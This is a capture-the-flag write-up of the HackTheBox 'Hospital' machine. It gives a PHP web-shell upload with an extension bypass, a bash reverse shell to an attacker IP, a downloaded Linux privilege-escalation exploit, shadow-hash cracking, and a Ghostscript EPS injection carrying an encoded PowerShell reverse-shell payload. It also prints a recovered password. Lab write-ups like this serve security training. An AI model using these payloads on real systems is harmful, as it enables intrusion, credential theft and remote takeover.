---
title: "Hospital HackTheBox Writeup: File Upload RCE and EPS Command Injection"
description: >-
  Hospital HackTheBox Medium Windows machine writeup covering Web Enumeration,
  Abusing file/ uploads p0wny-shell tool, Cracking Protected Hash Password, File
  command injection type .eps, with practical
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - medium
  - hospital
  - web-enumeration
  - abusing-file-uploads-p0wny-shell-tool
  - cracking-protected-hash-password
  - file-command-injection-type-eps
  - domain-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Hospital

{% embed url="https://app.hackthebox.com/machines/Hospital" %}

{% hint style="warning" %}
**Skills:**

* Web Enumeration
* Abusing file/ uploads p0wny-shell tool
* Cracking Protected Hash Password
* File command injection type .eps
* Domain-Privilege-Escalation
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1716).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1717).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**/ Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.241 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1719).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1720).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,53,88,135,139,389,443,445,464,593,636,1801,2103,2105,2107,2179,3268,3269,3389,5985,6059,6404,6406,6407,6410,6617,6639,8080,9389 10.10.11.241 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1721).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1722).png" alt=""><figcaption></figcaption></figure>

**Port 443 interface identification**

<figure><img src="../../../.gitbook/assets/image (1718).png" alt=""><figcaption></figcaption></figure>

**Port 8080 interface identification**

<figure><img src="../../../.gitbook/assets/image (1723).png" alt=""><figcaption></figcaption></figure>

**User creation:**

Creating a user to establish potential access to the target machine

<figure><img src="../../../.gitbook/assets/image (1724).png" alt=""><figcaption></figcaption></figure>

## Vulnerability File Upload:

<figure><img src="../../../.gitbook/assets/image (1731).png" alt=""><figcaption></figcaption></figure>

#### Exploitation initiale:

Attempt to exploit a file download vulnerability by inserting a malicious PHP file

```php
<?php
system($_GET['cmd'];
?>
```

The server automatically rejects upload requests for files with certain extensions.

<figure><img src="../../../.gitbook/assets/image (1729).png" alt=""><figcaption></figcaption></figure>

**Interception with Burp Suite:**

Using Burp Suite to intercept and analyze traffic to understand operating errors

<figure><img src="../../../.gitbook/assets/image (1730).png" alt=""><figcaption></figcaption></figure>

#### PHP Extension Modification:

Change the file extension from `.php` to `.phar` in the `filename` variable, and make sure the location is successfully accepted

<figure><img src="../../../.gitbook/assets/image (2052).png" alt=""><figcaption></figcaption></figure>

**Summary of Directories:**

Using Gobuster to identify directories on a web server and locate storage of uploaded medical images.

```bash
gobuster dir -u http://10.10.11.241:8080/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20
```

<figure><img src="../../../.gitbook/assets/image (1726).png" alt=""><figcaption></figcaption></figure>

#### File not interpreted:

The contents of a.phar file are not interpreted.

<figure><img src="../../../.gitbook/assets/image (2053).png" alt=""><figcaption></figcaption></figure>

**Use GitHub Tool to Create Shell:**

Using a GitHub project tool to bypass PHP file download restrictions and get shell access

{% embed url="https://github.com/flozz/p0wny-shell" %}

<figure><img src="../../../.gitbook/assets/image (2054).png" alt=""><figcaption></figcaption></figure>

**Launching a Reverse Shell:**

```bash
/usr/bin/bash -c 'bash -i >& /dev/tcp/10.10.15.18/444 0>&1'
```

Run a shell reverse to establish interactive access to the target machine and get total control.

<figure><img src="../../../.gitbook/assets/image (2055).png" alt=""><figcaption></figcaption></figure>

#### Once you have access to the Linux server, here are the commands to perform for terminal processing:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation (Linux Server):

**Identification of operating system version:**/ Use the `cat /etc/os-release` command to check the system version, note the presence of an old version of Ubuntu ("23.04").

<figure><img src="../../../.gitbook/assets/image (1705).png" alt=""><figcaption></figcaption></figure>

#### **Download script to remove privileges:**

Download the script from [GitHub](https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629?source=post_page-----ce86940a895f--------------------------------), which allows privilege escalation:

```bash
wget https://raw.githubusercontent.com/g1vi/CVE-2023-2640-CVE-2023-32629/main/exploit.sh
```

<figure><img src="../../../.gitbook/assets/image (1706).png" alt=""><figcaption></figcaption></figure>

#### **Extract hash passwords:** Extract hash passwords from `/etc/shadow` file.

<figure><img src="../../../.gitbook/assets/image (1707).png" alt=""><figcaption></figcaption></figure>

**Password cracking:**

Use the John the Ripper tool with a password list known to crack passwords:

```bash
john -w:/usr/share/wordlists/rockyou.txt hash.txt
```

<figure><img src="../../../.gitbook/assets/image (1708).png" alt=""><figcaption></figcaption></figure>

## Vulnerability: .eps File Injection

#### Test the credentials on the website accessible through port 443.

<figure><img src="../../../.gitbook/assets/image (1709).png" alt=""><figcaption></figcaption></figure>

**Discovered a restricted mailbox:**

Discover an email box that wants to receive a design in.eps format.

<figure><img src="../../../.gitbook/assets/image (1710).png" alt=""><figcaption></figcaption></figure>

**Ghostscript operation via.eps file:**

Use a [GitHub exploit](https://github.com/jakabakos/CVE-2023-36664-Ghostscript-command-injection/blob/main/CVE_2023_36664_exploit.py) based on [Ghostscript](https://github.com/jakabakos/CVE-2023-36664-Ghostscript-command-injection/blob/main/CVE_2023_36664_exploit.py) to execute malicious code through an `.eps` file extension.

<figure><img src="../../../.gitbook/assets/image (1659).png" alt=""><figcaption></figcaption></figure>

#### Use [RevShells](https://www.revshells.com/) to create the PowerShell payload:

<figure><img src="../../../.gitbook/assets/image (1658).png" alt=""><figcaption></figcaption></figure>

#### Injecting payload into.eps file:

Using the command to inject the payload with the shell reverse in the.eps file.

{% code fullWidth="true" %}
```bash
python3 exploit.py --inject --payload "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA2AC4AMgAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA=" --filename file.eps
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1661).png" alt=""><figcaption></figcaption></figure>

#### Listening with rlwrap:

Setting the wiretapping with rlwrap to wait for an incoming connection.

```bash
rlwrap nc -nlvp 4444
```

#### Sending mail with malicious EPS file:

<figure><img src="../../../.gitbook/assets/image (1662).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1663).png" alt="" width="563"><figcaption></figcaption></figure>

#### Discovery of a ghostscript.bat file:

Discovery of a ghostscript.bat file containing the password of "drbrown": `chr!$br0wn`

<figure><img src="../../../.gitbook/assets/image (1664).png" alt=""><figcaption></figcaption></figure>

#### First flag user.txt:

Discovery and recovery of the first flag user.txt.

<figure><img src="../../../.gitbook/assets/image (1665).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation Active Directory :

#### Privilege Escalation by going to the XAMPP web server.

<figure><img src="../../../.gitbook/assets/image (1666).png" alt=""><figcaption></figcaption></figure>

#### Creating a PHP file:

Create a PHP file containing the code "this is a test".

```bash
echo "this is a test" > test.php
```

#### Checking the web server:

Verify that the web server correctly inserts the PHP file.

<figure><img src="../../../.gitbook/assets/image (1667).png" alt=""><figcaption></figcaption></figure>

#### Reinject the PHP file from the [p0wny-shell](https://github.com/flozz/p0wny-shell) project:

{% embed url="https://github.com/flozz/p0wny-shell" %}

<pre class="language-bash"><code class="lang-bash">python3 -m http.server 8080

<strong>wget http://10.10.16.2:8080/shell.php -o shell.php
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1670).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1671).png" alt=""><figcaption></figcaption></figure>

#### Copy the [reverse shell](https://www.revshells.com/) payload into the pownyshell terminal:

<figure><img src="../../../.gitbook/assets/image (1672).png" alt=""><figcaption></figcaption></figure>

#### Listening with rlwrap:

```bash
rlwrap nc -nlvp 4444
```

### root.txt Flag Obtained:

<figure><img src="../../../.gitbook/assets/image (1674).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1409).png" alt="" width="563"><figcaption></figcaption></figure>
